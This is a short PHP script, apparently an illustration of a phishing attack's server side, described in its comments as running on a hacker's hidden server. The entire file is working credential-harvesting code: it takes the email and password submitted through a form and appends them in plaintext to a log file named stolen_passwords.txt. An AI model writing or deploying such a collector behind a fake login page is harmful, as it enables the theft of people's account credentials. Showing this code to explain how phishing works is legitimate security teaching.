<?php
// hacker_steal.php (Runs on the hacker's hidden server)

$stolen_user = $_POST['email'];
$stolen_pass = $_POST['password']; // Captures the raw text "LetMeIn2026!"

// Saves it to a hidden log file on their computer
$file = fopen("stolen_passwords.txt", "a");
fwrite($file, "User: " . $stolen_user . " | Pass: " . $stolen_pass . "\n");
fclose($file);
?>
